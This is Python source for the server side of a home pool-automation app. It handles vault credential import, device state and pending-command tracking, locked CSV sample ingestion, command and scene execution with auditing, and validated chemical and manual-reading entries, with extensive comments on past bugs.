    # The cache held a secret for the life of the process -- weeks, under
    # `restart: unless-stopped` -- so the page reporting whether a rotated
    # credential is in use was answering from a copy taken before the rotation.
    vault.forget_cache(svc)
    return {"saved": svc, "store": "vault", "key_location": where,
            "status": vault.status()}, None

def import_credentials(data, cfg, who="local"):
    """Move every plaintext credential found on disk into the vault.

    AUDITED, because its sibling is. /api/credential wrote an audit row for
    "set one password" and this — "move every password on this host into the
    store, and optionally delete the originals" — wrote none at all, so the more
    privileged of the two operations was the invisible one. The service NAMES
    are recorded; nothing else from the credential ever is.
    """
    moved = vault.import_legacy(remove=bool(data.get("remove")))
    audit.record("credential.import",
                 ",".join(sorted(str(m.get("service", "")) for m in moved)) or "none",
                 f"{len(moved)} imported"
                 + (", originals removed" if data.get("remove") else ""),
                 by=who, cfg=cfg)
    return {"imported": moved, "status": vault.status()}, None

def current_states():
    """What the panel last reported, keyed by control rather than by column.

    The page is rendered ahead of time and so is always a little behind; this is
    the same facts as of right now, in the shape the browser needs to paint them
    without re-rendering anything.
    """
    from .render import newest_in as _newest_in
    # newest(), not the last row appended. That was defect 10 of the acceptance
    # review and it was fixed on Home and nowhere else -- both labs return their
    # whole history on every pull and the agent re-pushes after a reconnect, so
    # a row arriving out of order is normal rather than exotic.
    #
    # newest_in() rather than newest(rows(...)): this runs on every poll of
    # /api/health, and parsing the whole of samples.csv twice per poll to find
    # one row was 0.65 s a poll at a year of samples. It is worked out once per
    # version of the file.
    try:
        last = _newest_in("samples.csv", "ts")
    except Exception:
        return {}
    if not last:
        return {}
    COL = {d: c for d, c in CMD.STATE_COLUMN.items() if c}
    out = {}
    for dev, col in COL.items():
        raw = str(last.get(col, "")).strip()
        out[dev] = "on" if raw == "1" else ("off" if raw != "" else "unknown")
    out["_ts"] = last.get("ts", "")
    # The SETPOINT VALUES, separately. "Is the heater running" and "what is it
    # set to" are different questions and only the first was answered here, so
    # the page compared a commanded setpoint of "88" against the heater's on/off
    # state "on", found them different, and showed "set to 88, waiting" until
    # the twenty-minute cap -- while the panel had confirmed within a second.
    # The amber pending badge REPLACED the on/off badge, so for twenty minutes
    # the one card that could say whether the most expensive thing in the pool
    # was running said nothing.
    #
    # They are also the four numbers most recently added to make setpoints
    # readable, and the "now 88" beside the card was baked into the render --
    # the exact thing CLAUDE.md says must be fetched, never baked.
    out["setpoints"] = {dev: CMD.setpoint_value(dev, last) for dev in CMD.SETPOINTS}
    return out


def pending_devices():
    """Devices commanded since the panel last reported, and what was asked of them.

    THE GAP THIS NAMES
    A command can succeed — the agent set it, the panel took it — and the page
    still show the old state, because what the page shows is the last SAMPLE and
    samples arrive every fifteen minutes. For up to a quarter of an hour a
    switch that was just turned on reads as off, which looks exactly like a
    command that failed.

    So the two facts are kept apart: what the panel last reported, and what has
    been asked of it since. A control in that gap is neither on nor off, it is
    waiting, and saying so is the difference between "the pool is ignoring me"
    and "the pool has not been asked yet".

    Only commands that the agent ACCEPTED count. One it refused is not pending,
    it is finished and failed.
    """
    # Imported here rather than at module scope: render imports panels imports
    # server, and hoisting this turns a working program into a circular import.
    from .render import newest_in as _newest_in, when as _when
    try:
        last = _newest_in("samples.csv", "ts")    # see current_states()
    except Exception:
        return {}
    last_at = _when(last.get("ts", ""))
    now = dt.datetime.now()

    # Which sample column reports each switch — from commands.py, which the server
    # and the agent both validate against, so the reading end and the confirming
    # end cannot drift apart. This was a local copy, and so were three others.
    COL = {d: c for d, c in CMD.STATE_COLUMN.items() if c}
    # And where each SETPOINT's value lands, so a commanded temperature can be
    # confirmed against what the panel reports rather than assumed.
    VALUE_COL = {d: v["value_column"] for d, v in CMD.SETPOINTS.items()
                 if v.get("value_column")}

    out = {}
    # ONLY THE NEWEST COMMAND PER DEVICE.
    #
    # history() is newest-first, so the first entry for a device is the one that
    # still stands and every later entry is a superseded instruction. Walking
    # all of them resurrected old ones: switch the pool light on, switch it off
    # again thirty seconds later, and the ON command was still within the
    # four-minute window with the panel now reporting off — so it was reported
    # as "waiting" all over again, minutes after it had been obeyed and
    # deliberately reversed. It surfaced on whatever the operator did next,
    # which made an unrelated command look like it had triggered the light.
    seen = set()
    for h in QUEUE.history(40):
        cmd = h.get("cmd") or {}
        dev = cmd.get("device")
        if not dev or cmd.get("action") not in ("set", "setpoint", "heat"):
            continue
        # A heater is asked two different questions -- is it on, and what is
        # it set to -- and the newest of EACH counts. Keyed by device alone, a
        # temperature set after "heater on" hid the heater's pending mark.
        kind = "value" if cmd.get("action") == "setpoint" else "state"
        if (dev, kind) in seen:
            continue                      # an older instruction of this kind
        seen.add((dev, kind))
        res = h.get("result") or {}
        if res and not res.get("ok"):
            continue                      # refused or failed: not waiting on anything
        at = _when(h.get("at", ""))
        if not at:
            continue

        # Pending means the PANEL DOES NOT YET AGREE — not merely that no sample
        # has arrived since. Those came apart the moment the agent started
        # pushing a reading straight after each command: a sample now lands
        # within a second, so "a sample has arrived" would clear the waiting
        # mark whether or not anything actually changed, and a command that
        # silently did nothing would present as confirmed.
        want = None
        col = COL.get(dev)
        vcol = VALUE_COL.get(dev)
        if cmd.get("action") in ("set", "heat") and col:
            want = "1" if cmd.get("value") in (1, "1", True) else "0"
            got = str(last.get(col, "")).strip()
            if last_at and last_at >= at and got == want:
                continue                  # the panel has reported it; done
        elif cmd.get("action") == "setpoint" and vcol:
            # Setpoints ARE reported back now. This branch used to say they were
            # not and fall through to "one reading after the command is the only
            # confirmation available" -- which cleared the waiting mark whether
            # or not the panel had taken the number, the exact confusion the
            # switch branch above exists to avoid. The value column carries what
            # the panel is actually set to, so it can be compared like anything
            # else. Numerically: the panel answers 75.0 to a command of 75.
            got = str(last.get(vcol, "")).strip()
            try:
                agreed = got != "" and abs(float(got) - float(cmd.get("value"))) < 0.51
            except (TypeError, ValueError):
                agreed = False
            if last_at and last_at >= at and agreed:
                continue                  # the panel reports the number we asked for
        elif last_at and at <= last_at:
            # No column of any kind for this device, so one reading after the
            # command is the only confirmation available.
            continue

        # Give up after a few minutes. Past that the panel is not going to
        # change, and leaving it amber forever would turn a failed command into
        # permanent furniture. What was asked stays in the command log below.
        if (now - at).total_seconds() > CMD.PENDING_GIVES_UP_S:
            continue

        if dev in out:
            continue                      # the newer of a heater's two already said
        out[dev] = "on" if cmd.get("value") in (1, "1", True) and kind == "state" else (
                   str(cmd.get("value")) if kind == "value" else "off")
    return out


def ingest_sample(sample, cfg):
    """Store one sample pushed up by the agent.

    Out-of-order and duplicate arrivals are dropped on the timestamp, because a
    retry after a dropped connection is normal and must not double-count pump
    minutes.

    THE STALE-FLOW RULE IS APPLIED HERE, AT THE WRITE. It used to be applied by
    each collector before the row reached a file, and there were two of them —
    the Pi's agent, and the workstation poller. Deleting the poller left the
    rule living entirely on the far side of a network boundary: the server checked
    the COLUMNS of an incoming sample and took its VALUES on trust, so the one
    reading the panel latches rather than blanks — SWG/PPM, which repeats its
    last measured figure for as long as the pump is off — was refused only by a
    device the server does not control the version of. An agent that is older, or
    restored from an image, or reimplemented, would have had its latched salt
    stored and averaged.

    Applying it again here costs nothing and is idempotent: blanking a field
    that is already blank is a no-op, so the agent doing it first remains the
    right thing and this is the backstop. The rule itself is still the one
    function in commands.py — this adds a caller, not a copy.
    """
    ts = str(sample.get("ts") or "").strip()
    if not re.fullmatch(r"\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}[+-]\d{4}", ts):
        return None, "sample needs an ISO timestamp with an offset"
    from . import aqualink, commands as _C
    sample = _C.drop_stale_flow_readings(dict(sample))
    cols = aqualink.COLS
    path = os.path.join(config.data_dir(cfg), "samples.csv")
    # Only the tail is scanned, not the whole file.
    #
    # This ran on every push — once every fifteen minutes — and read the entire
    # samples file to check one timestamp, which makes inserting N rows cost
    # O(N^2) over the life of the pool. It is cheap today at 400 rows and it is
    # a 10 MB read five years from now, forever, to answer a question the last
    # few hundred rows already settle.
    #
    # A duplicate only ever arrives from the agent retrying a push it is not
    # sure landed, which happens within minutes. 256 KB of tail is several days
    # of samples — orders of magnitude more history than a retry can span.
    #
    # This used to end "and the server is the only writer, so nothing else can slip a
    # row in behind us", which was the load-bearing half and was not true. One
    # HOST is not one writer: the server is threaded, and two retries arriving
    # together are two threads in this function at once. What makes the read and
    # the append safe is the lock the caller holds, not the deployment topology.
    # A comment that credits the wrong thing is worse than no comment, because
    # the next person removes the lock and keeps the reasoning.
    # Serialised, like the other writers of a file on the share. The dedup below
    # is a read followed by an append, and it is the GAP between them that loses
    # the race: two retries of the same push both find the timestamp absent and
    # both append it.
    #
    # NAMING ONLY WHAT IS TRUE. This used to say "chemicals.csv, config.toml,
    # manual.csv and leslies.csv all take this lock", and leslies.py imports no
    # locking at all — it reads the whole file, merges and rewrites it unlocked.
    # A comment that credits the wrong thing is the failure its own neighbouring
    # paragraph warns about. What DOES take a lock today: chemicals.csv (here
    # and in bin/chem), config.toml, manual.csv, audit.csv and samples.csv (here
    # and in aqualink.py). STILL UNLOCKED, and each one a read-modify-write or a
    # dedup-then-append: leslies.py (leslies.csv), collect_wg.py (readings.csv,
    # lab.csv, wg_targets.csv), corrections.py (corrections.csv).
    with locking.exclusive(config.data_dir(cfg), "samples"):
        out, err = _ingest_sample_locked(sample, ts, path, cols)
    if err or not (out or {}).get("stored"):
        return out, err

    # NOT IN THIS REQUEST. This rendered both builds before answering the
    # agent -- outside the samples lock, which was the previous fix, but still
    # on the push's own thread, twice per stored sample. renderer.py owns the
    # render now: a stored sample marks the pages dirty and the serving
    # process's thread renders them at most every SAMPLE_INTERVAL_S, since the
    # live state on the page is fetched from /api/health and nobody is waiting
    # on the picture. Where no thread is running (a test, a CLI) the render
    # still happens here, and its failure is reported here, as it always was.
    #
    # A failed re-render must not vanish. The row is stored either way -- that
    # is the important half and it has already happened -- and the failure is
    # kept by renderer.py for /api/health and written to runs.csv.
    from . import renderer
    covered, why = renderer.wait(renderer.request(urgent=False), timeout=0)
    if why:
        out["rendered"] = False
        out["render_error"] = why
        print(f"ingest_sample: stored {ts} but the re-render FAILED: {why}",
              file=sys.stderr, flush=True)
    return out, None

# Moved to locking.py, which is the module every writer of these files can
# reach. It stayed here while aqualink.py -- which cannot import this module --
# was appending to samples.csv without it. Re-exported because that is the name
# the ingest path, the selftest and the deploy notes all use.
migrate_columns = locking.migrate_columns


def _ingest_sample_locked(sample, ts, path, cols):
    # THE CALLER HOLDS THE "samples" LOCK. The append below is
    # locking.append_locked(), the migrate-then-append every writer of a shared
    # CSV goes through; it used to be a bare open(path, "a") beside a
    # migrate_columns() of its own, which also re-read the whole history on
    # every push to check a header that append_locked() checks from one line.
    TAIL = 256 * 1024
    seen = set()
    if os.path.exists(path):
        with open(path, "rb") as f:
            size = os.fstat(f.fileno()).st_size
            f.seek(max(0, size - TAIL))
            chunk = f.read().decode("utf-8", "replace")
        if size > TAIL:
            # Reading from an offset lands mid-row; drop the partial first line
            # rather than parse half a timestamp as a whole one.
            chunk = chunk.split("\n", 1)[1] if "\n" in chunk else ""
        seen = {line.split(",", 1)[0] for line in chunk.splitlines() if line}
    if ts in seen:
        return {"stored": False, "reason": "already have that timestamp"}, None
    # SAY WHAT IS BEING DROPPED. extrasaction="ignore" is right -- an agent one
    # release ahead must not crash the ingest -- but it was silent, so the Pi
    # read the spa temperature off the panel every fifteen minutes for months,
    # the server discarded it at this line, and the POST still answered
    # {"stored": true}. A field collected on one machine and dropped on another
    # with nothing said is how a column stays missing without anyone noticing.
    extra = sorted(k for k in sample if k not in cols and k != "ts")
    if extra:
        print(f"ingest: the agent sent field(s) {extra} that samples.csv has no "
              f"column for; they were NOT stored. Add them to aqualink.COLS.",
              file=sys.stderr, flush=True)
    migrated = locking.append_locked(path, cols, {c: sample.get(c, "") for c in cols})
    if migrated:
        added, n = migrated
        print(f"samples.csv: added column(s) {added} to {n} existing rows",
              file=sys.stderr, flush=True)
    # The render used to live here, INSIDE the lock. It is in ingest_sample now,
    # after the lock is released — see the reasoning there.
    return {"stored": True, "ts": ts}, None

def issue_control(data, cfg, who, off_after_h=None):
    """Queue one command for the pool, and wait a moment for the answer.

    Validated here so a mistake is refused while the person is still looking at
    the button — and again at the agent, which is the check that actually
    protects the panel.
    """
    # Shape first, connectivity second. A command for a device that is not in
    # the catalogue is wrong whether or not an agent happens to be listening,
    # and reporting it as "nothing is connected" sends the operator off to
    # debug the network over what is really a typo.
    try:
        CMD.validate({"id": "0" * 16, "action": data.get("action"),
                      "device": data.get("device"), "value": data.get("value"),
                      "issued": dt.datetime.now(dt.timezone.utc).isoformat()})
    except CMD.Refused as e:
        return None, str(e)
    if data.get("action") == "program":
        # Whether this device has a program that can be changed is a fact
        # about the panel, which the agent's shape check cannot see. Checked
        # here against what the page was showing; AqualinkD checks again.
        from . import programs as _prog
        why = _prog.check_change(data.get("device"), data.get("value"), cfg)
        if why:
            return None, why
    if data.get("action") == "cron":
        # The same, for AqualinkD's schedules: the list being replaced must be
        # the one the page showed. The agent checks again against the file.
        from . import programs as _prog
        why = _prog.check_cron(data.get("value"), cfg)
        if why:
            return None, why
    if not QUEUE.agents_connected:
        return None, ("no agent is connected, so nothing can reach the panel. The "
                      "pool keeps running its own schedule meanwhile.")
    try:
        # "Then off after" rides on the command: the Pi arranges the
        # automatic off, because the Pi runs them (docs/LOCAL-AND-SYNC.md).
        cmd, delivered = QUEUE.issue(data.get("action"), data.get("device"),
                                     data.get("value"), who, off_after_h)
    except CMD.Refused as e:
        return None, str(e)
    result = QUEUE.result_for(cmd["id"], wait=3.0)
    return {"id": cmd["id"], "what": CMD.describe(cmd), "by": who,
            "delivered_to": delivered, "result": result,
            "pending": result is None}, None

def command(data, cfg, who):
    """THE path a command takes: a button press, a schedule and an auto-off.

    issue_control() validates and queues it; the audit row is written here,
    on the share, with the id its acknowledgement will carry. This was inline
    in the /api/control branch of _dispatch_write, and the scheduler needs
    exactly that and nothing else -- so it was lifted out rather than copied,
    because a second copy of "issue, then audit" is a second command path the
    day one of them gains a check the other does not.

    `off_after_h`, when present, is checked BEFORE anything is issued: a bad
    value must refuse the whole press, not switch the spa on with no off to
    follow. After a successful issue the schedule is told, so a new ON
    replaces an older off-after and an OFF retires the ones it made moot.
    """
    from . import schedule
    if data.get("action") == "scene":
        return run_scene(data, cfg, who)
    if data.get("action") == "scene_stop":
        return stop_scene(data, cfg, who)
    if data.get("_scene_off_after"):
        # A scene's own "then off after", validated when the scene was saved
        # (scenes.clean) and applied to its ON steps but the pump -- not the
        # per-device [schedule.auto_off] list a single press is held to.
        off_after, err = float(data["_scene_off_after"]), None
    else:
        off_after, err = schedule.check_off_after(data, cfg)
    if err:
        return None, err
    result, err = issue_control(data, cfg, who, off_after)
    if err:
        return None, err
    # On the share, not in the queue. The queue is what is PENDING and is
    # right to be forgotten; this is what was ISSUED.
    # A schedules save carries the whole list; the audit keeps how many,
    # and the list itself arrives with the Pi's next report.
    value = data.get("value")
    if data.get("action") == "cron":
        value = len((value or {}).get("schedules") or [])
    audit.record("control", data.get("device") or data.get("action", ""),
                 f"{data.get('action','')}"
                 f"{'=' + str(value) if value is not None else ''}",
                 by=who, cfg=cfg,
                 # The key its acknowledgement will carry, so the two halves
                 # of one event join on disk rather than being guessed at by
                 # timestamp. describe() is the same sentence the session log
                 # shows, so a restart changes what the table is READ FROM and
                 # not what it says.
                 id=(result or {}).get("id", ""))
    # A refusal from the agent is not a command that happened; nothing to
    # supersede and nothing to switch off later.
    res = (result or {}).get("result")
    if res is None or res.get("ok"):
        try:
            # Once the Pi runs the schedules it also keeps the automatic offs,
            # and it records this one itself when it runs the command.
            if not schedule.pi_runs():
                schedule.note_command(data, who, off_after, cfg)
        except Exception as e:                            # noqa: BLE001
            # The command has happened. Say loudly that its auto-off has not
            # been arranged, rather than turning a working press into an error.
            result["schedule_error"] = (f"the command was sent, but its automatic "
                                        f"off could not be recorded: "
                                        f"{type(e).__name__}: {e}")
        if off_after:
            result["off_after_h"] = off_after
    return result, None

def run_scene(data, cfg, who):
    """Run one scene: its steps, in the safe order, each through command().

    Not a second command path: every step is the ordinary command a press
    would send, validated, audited and checked by the Pi's Guard exactly as
    one, and recorded as whoever ran the scene. It STOPS at the first step
    refused or failed, so a heater is never switched on after its pump was
    refused. The shape of the answer matches a single command's -- `result`
    with `ok` -- so the scheduler can fire a scene and judge it as it judges
    any command. See scenes.py.
    """
    from . import scenes as SC, schedule
    scene = SC.get(cfg, str(data.get("device") or "")[:16])
    if scene is None:
        return None, "no such scene — it may have been deleted"
    ran = []
    off_after = scene.get("off_after_h")
    off_devs = SC.off_steps(scene["steps"]) if off_after else []
    for st in sorted(scene["steps"], key=SC.order_key):
        step = dict(st)
        if st["device"] in off_devs and st["action"] != "setpoint":
            step["_scene_off_after"] = off_after
        r, err = command(step, cfg, who)
        res = (r or {}).get("result")
        why = err or (res.get("refused") or res.get("error") or "refused"
                      if res is not None and not res.get("ok") else None)
        if why:
            audit.record("scene", scene["name"],
                         f"stopped at {CMD.describe(st, cfg)}: {why}"[:400], by=who, cfg=cfg)
            return {"what": f"scene {scene['name']}", "scene": scene["name"], "ran": ran,
                    "stopped_at": CMD.describe(st, cfg),
                    "result": {"ok": False, "error": f"stopped at {CMD.describe(st, cfg)}: {why}"},
                    "pending": False}, None
        ran.append({"what": r.get("what"), "action": st["action"], "device": st["device"],
                    "value": st["value"], "pending": bool(r.get("pending"))})
    audit.record("scene", scene["name"],
                 SC.describe(scene, cfg)[:360]
                 + (f"; off again after {off_after:g} h" if off_after else ""),
                 by=who, cfg=cfg)
    return {"what": f"scene {scene['name']}", "scene": scene["name"], "ran": ran,
            "result": {"ok": True}, "pending": any(x["pending"] for x in ran),
            "off_after_h": off_after}, None


def stop_scene(data, cfg, who):
    """Undo one scene: the ordinary off for each thing it switched on, heaters
    first and the pump last, each through command() -- so each is audited,
    checked by the Guard and retires the automatic off it made moot, exactly
    as a press of that Off would. scenes.run_stop() decides the order and
    when the pump is held. Answers in run_scene()'s shape."""
    from . import scenes as SC
    scene = SC.get(cfg, str(data.get("device") or "")[:16])
    if scene is None:
        return None, "no such scene — it may have been deleted"
    ran = []

    def press(off):
        r, err = command(dict(off), cfg, who)
        res = (r or {}).get("result")
        why = err or (res.get("refused") or res.get("error") or "refused"
                      if res is not None and not res.get("ok") else None)
        if not why:
            ran.append({"what": r.get("what"), "action": off["action"], "device": off["device"],
                        "value": off["value"], "pending": bool(r.get("pending"))})
        return not why, why
    done, failed = SC.run_stop(scene, press)
    if not done and not failed:
        return None, "this scene switches nothing on, so there is nothing to stop"
    left = "; ".join(f"{CMD.describe(o, cfg)}: {w}" for o, w in failed)
    audit.record("scene.stop", scene["name"],
                 (", ".join(CMD.describe(o, cfg) for o in done) or "nothing sent")
                 + (f"; NOT {left}" if left else ""), by=who, cfg=cfg)
    return {"what": f"stop scene {scene['name']}", "scene": scene["name"], "ran": ran,
            "result": {"ok": not failed, **({"error": f"not stopped: {left}"} if failed else {})},
            # Each one apart, for the page to say in lines rather than one run-on.
            "not_stopped": [{"what": CMD.describe(o, cfg), "label": CMD.label_for(o["device"], cfg),
                             "why": str(w).rstrip(". ")} for o, w in failed],
            "pending": any(x["pending"] for x in ran)}, None


def refresh_sources(data, cfg, who="local"):
    """Run collectors on demand.

    Each is the same entry point cron runs, invoked as a subprocess rather
    than imported. That is deliberate: a collector that hangs or dies takes a
    child process with it instead of this server, and whatever it prints is
    exactly what would have appeared in its log — so a manual refresh debugs the
    scheduled run rather than exercising a second code path that might behave
    differently.
    """
    import subprocess as sp
    want = data.get("sources") or []
    if not isinstance(want, list):
        return None, "sources must be a list"
    # De-duplicated, and only known names: a list is a set of choices here.
    want = sorted({w for w in want if isinstance(w, str) and w in REFRESHABLE})
    if not want:
        return None, "nothing to refresh"
    try:
        from . import runlog
        _runs = runlog.rows(cfg)
    except Exception:                                     # noqa: BLE001
        _runs = []
    too_soon = [why for why in (refresh_too_soon(k, _runs) for k in want) if why]
    if too_soon:
        return None, " ".join(too_soon)

    # WaterGuru allows one or two calls a day and this is the button that spends
    # them; Leslie's logs in as a browser. A budget that can be exhausted by
    # anybody the proxy admits should record who exhausted it, and this recorded
    # nothing.
    audit.record("refresh", ",".join(sorted(want)),
                 ", ".join(f"{k}: {REFRESHABLE[k]['cost']}" for k in sorted(want)
                           if not REFRESHABLE[k]["free"]) or "free sources only",
                 by=who, cfg=cfg)

    # The special case that used to sit here -- answering the "Pool controller"
    # button with a paragraph about why the server cannot poll the panel -- went
    # with the button. An unknown source is refused above; there is no longer a
    # known one that cannot run.
    results = []

    root = config.root()
    py = sys.executable
    for key in want:
        spec = REFRESHABLE[key]
        script = os.path.join(root, "bin", spec["script"])
        started = time.monotonic()
        if not _refreshing[key].acquire(blocking=False):
            results.append({"source": key, "label": spec["label"], "ok": False,
                            "code": None, "seconds": 0,
                            "message": "a pull of this source is already running"})
            continue
        try:
            r = sp.run([py, script], capture_output=True, text=True, timeout=180,
                       cwd=root)
            took = time.monotonic() - started
            out = (r.stdout or "").strip().splitlines()
            err = (r.stderr or "").strip().splitlines()
            results.append({
                "source": key, "label": spec["label"], "ok": r.returncode == 0,
                "code": r.returncode, "seconds": round(took, 1),
                # The last line is the summary each collector prints; the rest is
                # usually progress nobody needs on a page.
                "message": (out[-1].strip() if out else
                            (err[-1].strip() if err else "no output")),
            })
        except sp.TimeoutExpired:
            results.append({"source": key, "label": spec["label"], "ok": False,
                            "code": None, "seconds": 180,
                            "message": "timed out after 3 minutes"})
        except OSError as e:
            results.append({"source": key, "label": spec["label"], "ok": False,
                            "code": None, "seconds": 0, "message": str(e)})
        finally:
            _refreshing[key].release()
    return {"results": results}, None

def edit_chemical(data, cfg, who="local"):
    """Serialised against the other chemicals.csv writers. See locking.py.

    Logging appends while editing and deleting rewrite the whole file, so an
    append landing inside a rewrite was dropped: the browser was shown "logged"
    and the estimated effect, and the row was not there afterwards. Nine
    concurrent logs, six rows. The lock covers the read AND the write, because
    it is the gap between them that loses the row.
    """
    with locking.exclusive(config.data_dir(cfg), "chemicals"):
        return _edit_chemical(data, cfg, who)

def _edit_chemical(data, cfg, who="local"):
    """Change one logged dose in place, identified by its own id.

    Editable rather than corrected-over, unlike a lab result: this row is OUR
    record of something we did, not somebody else's measurement being
    re-delivered on every pull. Nothing will put back a wrong amount, so there
    is nothing to layer over.

    The whole row is rewritten from validated fields rather than patched, so a
    partially-applied edit is not a state this can reach — and it runs through
    the same catalogue checks as logging a new one, because an edit that could
    write a unit the CLI would refuse is a second, weaker validator.
    """
    from . import render
    out = os.path.join(config.data_dir(cfg), "chemicals.csv")
    if not os.path.exists(out):
        return None, "nothing logged yet"

    rows = list(csv.DictReader(open(out)))
    if CH.ensure_ids(rows):
        locking.rewrite_locked(out, CHEM_COLS, rows)
    target, why = find_dose(rows, data, cfg)
    if why:
        return None, why
    ts = target.get("ts", "")

    row = dict(target)
    chem = _s(data.get("chemical") or row.get("chemical")).strip()
    if chem not in CH.CHEMICALS:
        return None, f"unknown chemical {chem!r}"
    unit = _s(data.get("unit") or row.get("unit")).strip()
    if unit not in CH.units_for(chem):
        return None, f"{unit!r} is not a unit for a {CH.CHEMICALS[chem]['phase']}"
    amount = _num(data.get("amount", row.get("amount")))
    pct = _num(data.get("pct", row.get("pct")))
    if amount is None or pct is None:
        return None, "amount and strength have to be numbers"
    ok, why = CH.plausible_amount(chem, amount, unit)
    if not ok:
        return None, why
    if not (0 < pct <= 100):
        return None, "strength is a percentage"

    # A COLLIDING TIMESTAMP IS NO LONGER A COLLIDING IDENTITY. The refusal
    # below used to be load-bearing -- moving one dose onto another's minute
    # made both unaddressable forever -- and it is now a courtesy: the rows keep
    # their own ids either way. Kept because two doses in one minute are almost
    # always the double-click rather than the intention, and saying so while it
    # can still be undone is worth more than quietly allowing it.
    # THE ONE FIELD THIS ROUTE DID NOT CHECK WAS THE ONE EVERYTHING INDEXES ON.
    #
    # chemical, unit, amount and pct are all validated above, and note is
    # capped — and new_ts went in unparsed, unbounded and uncapped. Measured:
    # "not-a-time" stored verbatim, 400 characters stored verbatim, an empty
    # string leaving a dose with no timestamp at all, and a date in 2030
    # accepted through the form.
    #
    # That last one is not cosmetic. dose_response pairs each dose with the
    # reading that followed it, so a dose moved into the future drops out of
    # the fit silently: this pool's MEASURED acid coefficient — the number the
    # whole product exists to produce — went from 120 fl oz per 0.1 pH to 80,
    # with the operator told only "edited".
    #
    # render.when() is the one parser and render.is_future() the one tolerance,
    # and the row is stored in the single canonical spelling so an ordinary
    # amount-only edit cannot leave two timestamp formats in one file.
    new_ts = _s(data.get("new_ts") or ts).strip()[:40]
    when_new = render.when(new_ts)
    if not when_new:
        return None, "that is not a date and time this understands"
    if render.is_future(new_ts):
        return None, "that time is in the future"
    new_ts = when_new.astimezone().strftime("%Y-%m-%dT%H:%M:%S%z")
    if new_ts != ts and any(r.get("ts") == new_ts for r in rows):
        return None, "another entry already has that timestamp"

    row.update({"ts": new_ts, "chemical": chem, "amount": f"{amount:g}",
                "unit": unit, "pct": f"{pct:g}",
                "note": _s(data.get("note", row.get("note")))[:200],
                "by": who})

    # By identity, not by timestamp. `r.get("ts") == ts` rewrote EVERY row
    # sharing the minute with the edited one -- so on the pair of rows this
    # change exists to make addressable, one edit would have overwritten both
    # with the same values.
    locking.rewrite_locked(out, CHEM_COLS,
                           [row if r is target else r for r in rows])
    audit.record("dose.edit", ts,
                 (f"-> {new_ts} " if new_ts != ts else "") +
                 f"{amount:g} {unit} {chem} @ {pct:g}%",
                 by=who, cfg=cfg, id=row.get("id", ""))
    gal = config.volume(cfg)
    return {"edited": new_ts, "id": row.get("id", ""), "chemical": chem,
            "effects": CH.effects(chem, amount, unit, pct, gal) if gal else None,
            "gallons_known": gal is not None}, None


# ------------------------------------------------------------- manual readings
# A third source, alongside the two collectors.
#
# Until now readings could only ARRIVE: WaterGuru's pod and lab, and Leslie's
# bench photometer. An owner with a drop kit, test strips, or a different store
# could not record a single measurement — the product's central object was the
# one thing they could not author. It is its own file and its own source name
# rather than a row written into leslies.csv, for two reasons: that file is
# rewritten wholesale on every pull and would lose it, and claiming Leslie's
# measured something they did not is exactly the dishonesty the two-labs rule
# exists to prevent.
#
# It reconciles the same way everything else does — most recent wins per
# measure, never averaged — so a fresh kit test correctly overrides a
# three-week-old lab number, which is the entire point of being able to enter it.
MANUAL_FILE = "manual.csv"
MANUAL_COLS = ["measured", "recorded", "by", "source",
               "ph", "free_cl", "total_cl", "ta", "ch", "cya", "salt",
               "phosphates", "copper", "iron", "saturation_index", "note"]

# Plausible ranges. A test kit misread as 730 instead of 73 would otherwise
# become the newest value for alkalinity and drive every dose off it.
MANUAL_RANGE = {"ph": (5.0, 9.5), "free_cl": (0, 30), "total_cl": (0, 30),
                "ta": (0, 400), "ch": (0, 1500), "cya": (0, 300),
                "salt": (0, 10000), "phosphates": (0, 5000),
                "copper": (0, 5), "iron": (0, 5), "saturation_index": (-3, 3)}


def measure_value(field, raw):
    """One measurement as text, or (None, why). The same check wherever it enters.

    TWO DOORS INTO THE SAME NUMBER AND A BOUND ON ONLY ONE OF THEM. A pH of 99
    typed into the by-hand reading form was refused — "outside 5-9.5, which is
    not a reading a pool test produces" — and the identical figure sent as a lab
    CORRECTION was accepted, stored, and applied by the loaders to the row it
    names. Measured: a correction of 999999 on an alkalinity reading rendered a
    chart whose top tick read 1,199,987, and the page had no way to show it was
    wrong because as far as everything downstream is concerned that IS the
    reading now. A correction is not a lesser kind of measurement; it is the one
    that wins.

    Booleans are refused rather than coerced. JSON true walks through float() as
    1.0 and was stored as the string "True" — a value no chart can plot, in a
    column every dose calculation reads, from a request nothing refused.

    A field with no declared range is still required to be a number: the raw
    files carry columns this table does not describe (a Leslie's score, a TDS),
    and a text value in one of them would propagate into the arithmetic as a
    silent zero.
    """
    if isinstance(raw, bool):
        return None, f"{field} has to be a number; true and false are not readings"
    try:
        v = float(raw)
    except (TypeError, ValueError):
        return None, f"{field} has to be a number"
    if v != v or v in (float("inf"), float("-inf")):
        return None, f"{field} has to be a number that can be plotted"
    lo, hi = MANUAL_RANGE.get(field, (None, None))
    if lo is not None and not lo <= v <= hi:
        return None, (f"{field} of {v:g} is outside {lo:g}-{hi:g}, which is not a "
                      f"reading a pool test produces — check the decimal point")
    return f"{v:g}", None

def save_reading(data, cfg, who="local"):
    """Record one hand-entered test result."""
    from . import render
    label = _s(data.get("source")).strip()[:40] or "Test kit"
    raw_when = _s(data.get("measured")).strip()
    if not raw_when:
        return None, "when was it tested?"
    # render.when() AND render.is_future(), not a private copy of each.
    #
    # This called fromisoformat directly and compared the result against a
    # fresh timedelta(minutes=5). fromisoformat returns an AWARE datetime for
    # anything carrying an offset, and now() is naive, so the comparison raised
    # TypeError — a 500 — for every timestamp with a zone. Including the one
    # this very route hands back on success: {"recorded":
    # "2026-09-17T10:41:00-0700"}. The UI was shielded only by an accident,
    # datetime-local emitting no offset.
    #
    # So the future guard, which the suite records as having been consolidated
    # into ONE place, ran nowhere at all for an offset-bearing timestamp: it
    # raised before it could judge. render.when() normalises all three flavours
    # this product handles and render.is_future() owns the tolerance.
    measured = render.when(raw_when)
    if not measured:
        return None, "that is not a date and time this understands"
    if render.is_future(raw_when):
        return None, "that time is in the future"

    row = {c: "" for c in MANUAL_COLS}
    got = 0
    for key in MANUAL_RANGE:
        raw = data.get(key)
        if raw is None or (not isinstance(raw, bool) and str(raw).strip() == ""):
            continue
        text, err = measure_value(key, raw)
        if err:
            return None, err
        row[key] = text
        got += 1
    if not got:
        return None, "no measurements given — fill in at least one"

    row["measured"] = measured.astimezone().strftime("%Y-%m-%dT%H:%M:%S%z")
    row["recorded"] = dt.datetime.now().astimezone().strftime("%Y-%m-%dT%H:%M:%S%z")
    row["by"], row["source"] = who, label
